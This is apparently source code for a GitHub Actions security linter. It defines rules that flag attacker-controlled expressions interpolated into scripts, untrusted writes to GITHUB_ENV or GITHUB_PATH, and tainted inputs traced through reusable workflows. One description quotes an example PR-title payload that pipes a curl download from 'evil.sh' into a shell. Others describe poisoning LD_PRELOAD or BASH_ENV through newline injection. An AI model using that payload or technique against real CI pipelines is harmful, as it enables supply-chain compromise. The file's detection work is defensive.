package rules

import (
	"fmt"
	"regexp"
	"strings"

	"github.com/nshekhawat/wfguard/v2/internal/findings"
	"github.com/nshekhawat/wfguard/v2/internal/workflow"
)

// codeInputs maps actions to inputs whose value is evaluated as code.
var codeInputs = map[string]string{
	"actions/github-script":     "script",
	"azure/cli":                 "inlinescript",
	"azure/powershell":          "inlinescript",
	"appleboy/ssh-action":       "script",
	"cardinalby/js-eval-action": "expression",
}

// codeSinks returns the code-evaluating strings of a step with a position
// resolver for byte offsets inside them.
func codeSinks(wf *workflow.Workflow, st *workflow.Step) []struct {
	Text string
	What string
	At   func(off int) workflow.Pos
} {
	type S = struct {
		Text string
		What string
		At   func(off int) workflow.Pos
	}
	var out []S
	if st.IsRun() {
		out = append(out, S{st.Run, "run", func(o int) workflow.Pos { return wf.PosIn(st.RunNode, o) }})
	}
	if in, ok := codeInputs[st.ActionName()]; ok {
		for _, kv := range st.With {
			if strings.EqualFold(kv.Key, in) {
				kv := kv
				out = append(out, S{kv.Value, "with." + kv.Key, func(o int) workflow.Pos { return wf.PosIn(kv.Node, o) }})
			}
		}
	}
	return out
}

// ---- expression-injection -------------------------------------------------

// ExpressionInjection flags attacker-controlled contexts interpolated into
// code (run: scripts, github-script) — the root cause of the Ultralytics,
// Nx s1ngularity and elementary-data compromises.
type ExpressionInjection struct{}

func (ExpressionInjection) Meta() Meta {
	return Meta{
		ID: "expression-injection", Title: "Attacker-controlled expression in a script",
		Category: CatInjection, Severity: findings.Critical, Confidence: findings.ConfHigh,
		Summary: "`${{ github.event.* }}` text controlled by outsiders is interpolated into a shell or JavaScript sink.",
		Description: "GitHub expands `${{ }}` before the shell runs, so a PR title like `\"; curl evil.sh | sh #` becomes code. " +
			"In workflows triggered by `pull_request_target`, `issue_comment`, `issues` or `workflow_run` the injected code runs with secrets, " +
			"a write-capable `GITHUB_TOKEN` and cache write access.",
		Remediation: "Pass the value through an environment variable and reference it quoted:\n\n" +
			"```yaml\n- env:\n    TITLE: ${{ github.event.pull_request.title }}\n  run: echo \"$TITLE\"\n```\n\n`wfguard fix` applies this rewrite automatically.",
		References: []string{
			"https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections",
			"https://securitylab.github.com/resources/github-actions-untrusted-input/",
		},
		CWE: []string{"CWE-78", "CWE-94"}, Scorecard: "Dangerous-Workflow", AutoFix: true,
	}
}

var evalRe = regexp.MustCompile(`\b(eval|bash\s+-c|sh\s+-c|zsh\s+-c|source\s+<\(|python3?\s+-c|node\s+-e|Invoke-Expression|iex)\b`)

func (r ExpressionInjection) Check(c *Context) []findings.Finding {
	m := r.Meta()
	var out []findings.Finding
	forEachStep(c.Repo, func(wf *workflow.Workflow, j *workflow.Job, st *workflow.Step) {
		base := triggerSeverity(wf)
		for _, s := range codeSinks(wf, st) {
			for _, e := range workflow.Expressions(s.Text) {
				ctx, ok := workflow.UntrustedContext(e.Text)
				via := ""
				if !ok {
					// ${{ env.X }} is expanded before the shell runs, so it
					// injects just the same when X holds untrusted data.
					if via, ctx, ok = taintedEnvRef(st, e.Text); !ok {
						continue
					}
				}
				f := c.New(m, wf, j, st, s.At(e.Offset))
				f.Severity = base
				f.Discriminator = e.Text
				f.Message = fmt.Sprintf("`%s` is attacker-controlled and expanded directly into `%s`.", ctx, s.What)
				f.Evidence = sourceLine(wf, workflow.Pos{Line: f.Line})
				f.Fix = fmt.Sprintf("Move `${{ %s }}` into the step's `env:` and reference it as a quoted shell variable.", e.Text)
				if via != "" {
					f.Message = fmt.Sprintf("`${{ env.%s }}` holds attacker-controlled `%s` and is expanded directly into `%s`.", via, ctx, s.What)
					f.Fix = fmt.Sprintf("Reference the variable through the shell (`\"$%s\"`) instead of `${{ env.%s }}`.", via, via)
				}
				if g, _ := gate(j, st); g != "" {
					f.Severity = f.Severity.Lower()
					f.Message += " Guarded by " + g + ", which limits who can trigger it."
				}
				if wf.IsAction() {
					f.Confidence = findings.ConfMedium
					f.Message += " (composite action: severity depends on the calling workflow's trigger)"
				}
				out = append(out, f)
			}
		}
		// Env indirection is safe for plain expansion, but not when the
		// variable is re-evaluated (eval, sh -c, python -c ...).
		if st.IsRun() {
			for _, kv := range st.VisibleEnv() {
				ctx, ok := untrustedIn(kv.Value)
				if !ok || !workflow.ReferencesEnv(st.Run, kv.Key) {
					continue
				}
				for _, line := range strings.Split(st.Run, "\n") {
					if evalRe.MatchString(line) && workflow.ReferencesEnv(line, kv.Key) {
						f := c.New(m, wf, j, st, wf.PosOf(st.RunNode, line))
						f.Severity = base.Lower()
						f.Confidence = findings.ConfMedium
						f.Message = fmt.Sprintf("Env var `%s` carries attacker-controlled `%s` and is re-evaluated as code.", kv.Key, ctx)
						f.Evidence = strings.TrimSpace(line)
						f.Fix = "Never pass untrusted values to eval/`sh -c`/`python -c`; treat them strictly as data."
						out = append(out, f)
						break
					}
				}
			}
		}
	})
	return out
}

var envRefRe = regexp.MustCompile(`\benv\.([a-z0-9_]+)`)

// taintedEnvRef reports whether expr reads an env variable (visible to st)
// whose value is an attacker-controlled expression.
func taintedEnvRef(st *workflow.Step, expr string) (name, ctx string, ok bool) {
	for _, m := range envRefRe.FindAllStringSubmatch(workflow.Normalize(expr), -1) {
		for _, kv := range st.VisibleEnv() {
			if strings.EqualFold(kv.Key, m[1]) {
				if ctx, ok := untrustedIn(kv.Value); ok {
					return kv.Key, ctx, true
				}
			}
		}
	}
	return "", "", false
}

func untrustedIn(s string) (string, bool) {
	for _, e := range workflow.Expressions(s) {
		if ctx, ok := workflow.UntrustedContext(e.Text); ok {
			return ctx, true
		}
	}
	return "", false
}

// ---- github-env -------------------------------------------------------------

// GitHubEnvInjection flags untrusted data written to $GITHUB_ENV or
// $GITHUB_PATH, which lets an attacker set LD_PRELOAD, NODE_OPTIONS,
// BASH_ENV or PATH for every later step.
type GitHubEnvInjection struct{}

func (GitHubEnvInjection) Meta() Meta {
	return Meta{
		ID: "github-env-injection", Title: "Untrusted data written to GITHUB_ENV / GITHUB_PATH",
		Category: CatInjection, Severity: findings.Critical, Confidence: findings.ConfMedium,
		Summary: "Attacker-controlled data is appended to `$GITHUB_ENV` or `$GITHUB_PATH`.",
		Description: "Variables written to `$GITHUB_ENV` apply to every later step. An attacker who controls the content can inject a newline " +
			"and set `NODE_OPTIONS`, `LD_PRELOAD`, `BASH_ENV` or `PATH`, gaining code execution in the privileged job. Artifacts downloaded in " +
			"`workflow_run` workflows are a common source of such data.",
		Remediation: "Validate the value against a strict pattern before writing it, use a random heredoc delimiter, or pass it between steps via `$GITHUB_OUTPUT` and `env:` instead.",
		References:  []string{"https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions"},
		CWE:         []string{"CWE-77", "CWE-454"},
	}
}

var envFileRe = regexp.MustCompile(`(?i)(>>?|tee\s+(-a\s+)?)\s*"?\$\{?(env:)?(GITHUB_ENV|GITHUB_PATH)\b`)

func (r GitHubEnvInjection) Check(c *Context) []findings.Finding {
	m := r.Meta()
	var out []findings.Finding
	forEachStep(c.Repo, func(wf *workflow.Workflow, j *workflow.Job, st *workflow.Step) {
		if !st.IsRun() || !envFileRe.MatchString(st.Run) {
			return
		}
		artifact := artifactDownloadedBefore(j, st.Index)
		for _, line := range strings.Split(st.Run, "\n") {
			if !envFileRe.MatchString(line) {
				continue
			}
			src := ""
			if ctx, ok := untrustedIn(line); ok {
				src = "`" + ctx + "`"
			} else {
				for _, kv := range st.VisibleEnv() {
					if ctx, ok := untrustedIn(kv.Value); ok && workflow.ReferencesEnv(line, kv.Key) {
						src = "`$" + kv.Key + "` (from `" + ctx + "`)"
						break
					}
				}
			}
			if src == "" && artifact != "" && regexp.MustCompile(`\$\(\s*cat\b|<\s*[\w./-]+|\bcat\s+[\w./-]+`).MatchString(line) {
				src = "file content from an artifact downloaded by " + artifact
			}
			if src == "" {
				continue
			}
			f := c.New(m, wf, j, st, wf.PosOf(st.RunNode, line))
			f.Severity = triggerSeverity(wf)
			f.Message = "Writes " + src + " to " + envFileRe.FindStringSubmatch(line)[4] + "; a newline in the value lets the attacker set arbitrary variables for later steps."
			f.Evidence = strings.TrimSpace(line)
			f.Fix = "Validate the value (e.g. `[[ \"$V\" =~ ^[0-9]+$ ]]`) before writing it, or avoid GITHUB_ENV for untrusted data."
			out = append(out, f)
		}
	})
	return out
}

// artifactDownloadedBefore returns a description of an artifact download
// earlier in the job (only meaningful for workflow_run workflows).
func artifactDownloadedBefore(j *workflow.Job, idx int) string {
	if !j.Workflow.On.Has("workflow_run") {
		return ""
	}
	for _, s := range j.Steps {
		if s.Index >= idx {
			break
		}
		if d := artifactDownload(s); d != "" {
			return d
		}
	}
	return ""
}

func artifactDownload(s *workflow.Step) string {
	switch s.ActionName() {
	case "actions/download-artifact", "dawidd6/action-download-artifact":
		return "`" + s.Uses + "`"
	case "actions/github-script":
		if strings.Contains(strings.ToLower(s.With.Value("script")), "artifact") {
			return "a github-script artifact download"
		}
	}
	if s.IsRun() && regexp.MustCompile(`gh\s+run\s+download|/actions/artifacts/`).MatchString(s.Run) {
		return "`gh run download`"
	}
	return ""
}

// ---- input-injection (call graph) -------------------------------------------

// InputInjection follows `${{ inputs.* }}` in reusable workflows and
// composite actions back through the repository's call graph to decide
// whether any caller can feed attacker-controlled data into the sink.
type InputInjection struct{}

func (InputInjection) Meta() Meta {
	return Meta{
		ID: "input-injection", Title: "Workflow/action input interpolated into a script",
		Category: CatInjection, Severity: findings.Medium, Confidence: findings.ConfMedium,
		Summary: "`${{ inputs.* }}` is expanded directly into a script in a reusable workflow or composite action.",
		Description: "Inputs are only as trusted as the caller. wfguard builds the local call graph (`uses: ./.github/workflows/x.yml`, " +
			"`uses: ./path/to/action`) and escalates to the caller's trigger severity when any caller passes attacker-controlled data, " +
			"directly or through another layer of inputs. With no local caller (a published action), the finding stays medium because " +
			"external callers routinely pass PR titles and branch names.",
		Remediation: "Bind the input to an environment variable (`env: FOO: ${{ inputs.foo }}`) and reference `\"$FOO\"`.",
		CWE:         []string{"CWE-78", "CWE-94"}, AutoFix: true,
	}
}

type callSite struct {
	caller *workflow.Workflow
	job    *workflow.Job
	step   *workflow.Step // nil for reusable-workflow calls
	with   workflow.Map
}

func (r InputInjection) Check(c *Context) []findings.Finding {
	m := r.Meta()
	callers := callGraph(c.Repo)
	memo := map[string]*taint{}

	var out []findings.Finding
	forEachStep(c.Repo, func(wf *workflow.Workflow, j *workflow.Job, st *workflow.Step) {
		if !wf.IsAction() && !wf.On.Has("workflow_call") {
			return
		}
		for _, s := range codeSinks(wf, st) {
			for _, e := range workflow.Expressions(s.Text) {
				for _, in := range workflow.InputRefs(e.Text) {
					f := c.New(m, wf, j, st, s.At(e.Offset))
					f.Discriminator = e.Text
					f.Evidence = sourceLine(wf, workflow.Pos{Line: f.Line})
					f.Fix = fmt.Sprintf("Bind `inputs.%s` to an env var on this step and reference it quoted.", in)
					t := inputTaint(c.Repo, callers, wf, in, memo, 0)
					switch {
					case t != nil:
						f.Severity = t.severity
						f.Confidence = findings.ConfHigh
						f.Message = fmt.Sprintf("Input `%s` receives attacker-controlled `%s` via %s, and is expanded into `%s`.", in, t.ctx, t.chain, s.What)
					case len(callers[wf.Path]) == 0:
						f.Message = fmt.Sprintf("Input `%s` is expanded into `%s`; no caller in this repository, so external callers may pass untrusted data.", in, s.What)
					default:
						f.Severity = findings.Low
						f.Message = fmt.Sprintf("Input `%s` is expanded into `%s`; local callers pass trusted values today.", in, s.What)
					}
					out = append(out, f)
				}
			}
		}
	})
	return out
}

type taint struct {
	ctx      string
	chain    string
	severity findings.Severity
}

// callGraph maps callee path -> call sites.
func callGraph(r *workflow.Repo) map[string][]callSite {
	g := map[string][]callSite{}
	for _, wf := range r.All() {
		for _, j := range wf.Jobs {
			if j.IsCall() {
				if callee := r.LocalWorkflow(j.Uses); callee != nil {
					g[callee.Path] = append(g[callee.Path], callSite{caller: wf, job: j, with: j.With})
				}
			}
			for _, st := range j.Steps {
				if callee := r.LocalAction(st.Uses); callee != nil {
					g[callee.Path] = append(g[callee.Path], callSite{caller: wf, job: j, step: st, with: st.With})
				}
			}
		}
	}
	return g
}

// inputTaint returns how attacker data reaches input `in` of callee, or nil.
func inputTaint(r *workflow.Repo, g map[string][]callSite, callee *workflow.Workflow, in string, memo map[string]*taint, depth int) *taint {
	key := callee.Path + "#" + in
	if t, ok := memo[key]; ok {
		return t
	}
	memo[key] = nil // break cycles
	if depth > 6 {
		return nil
	}
	var best *taint
	for _, cs := range g[callee.Path] {
		var val string
		for _, kv := range cs.with {
			if strings.EqualFold(kv.Key, in) {
				val = kv.Value
			}
		}
		if val == "" {
			continue
		}
		where := cs.caller.Path + " › " + cs.job.ID
		var t *taint
		if ctx, ok := untrustedIn(val); ok {
			t = &taint{ctx: ctx, chain: "`" + where + "`", severity: triggerSeverity(cs.caller)}
		} else if cs.caller.IsAction() || cs.caller.On.Has("workflow_call") {
			for _, e := range workflow.Expressions(val) {
				for _, up := range workflow.InputRefs(e.Text) {
					if ut := inputTaint(r, g, cs.caller, up, memo, depth+1); ut != nil {
						t = &taint{ctx: ut.ctx, chain: ut.chain + " → `" + where + "`", severity: ut.severity}
					}
				}
			}
		}
		if t != nil {
			if g, _ := gate(cs.job, cs.step); g != "" {
				t.severity = t.severity.Lower()
			}
			if best == nil || t.severity.Order() > best.severity.Order() {
				best = t
			}
		}
	}
	memo[key] = best
	return best
}
